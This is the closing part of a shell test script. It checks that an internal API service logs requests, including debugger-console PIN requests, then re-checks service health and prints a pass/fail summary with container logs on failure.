check("debugger console requests are logged", any(r["path"] == "/console" and "cmd=pinauth" in r["query"] for r in records))
raise SystemExit(0 if all(checks) else 1)
EOF
while IFS= read -r line; do
  case "$line" in
    PASS*) pass "${line#PASS }" ;;
    FAIL*) fail "${line#FAIL }" ;;
    *) echo "    $line" ;;
  esac
done < "$TMP/log.out"
: > "$OUT"
echo "  sample line: $(docker exec "$APP" tail -n 1 /var/lib/internal-api/logs/api.log | head -c 420)"

req GET /health
expect "service is still healthy after the run" 200 '"status": "ok"'

# --------------------------------------------------------------------------
printf '\n== Result: %d passed, %d failed\n' "$PASS" "$FAIL"
if [ "$FAIL" -gt 0 ]; then
  printf 'Failed checks:%b\n' "$FAILED"
  echo "--- service log (tail) ---"
  docker logs "$APP" 2>&1 | tail -40
  exit 1
fi
exit 0
